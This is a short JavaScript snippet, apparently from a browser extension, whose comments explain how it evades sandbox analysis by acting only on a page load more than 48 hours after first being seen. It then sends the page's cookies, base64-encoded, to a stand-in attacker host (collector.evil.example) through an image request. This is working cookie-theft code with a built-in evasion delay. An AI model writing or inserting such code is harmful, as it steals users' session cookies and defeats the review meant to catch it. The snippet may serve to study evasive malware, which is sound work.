// Not a timer: the decision is made once, when the page loads, by comparing Date.now() with a stored first-seen time.
// A sandbox that only advances the clock AFTER the page has loaded never lets this fire.
chrome.storage.local.get('firstSeen').then((r) => {
  if (!r.firstSeen) {
    chrome.storage.local.set({ firstSeen: Date.now() });
    return; // first sighting: stay quiet
  }
  if (Date.now() - r.firstSeen > 48 * 3600 * 1000) {
    new Image().src = 'https://collector.evil.example/lt?d=' + btoa(document.cookie);
  }
});
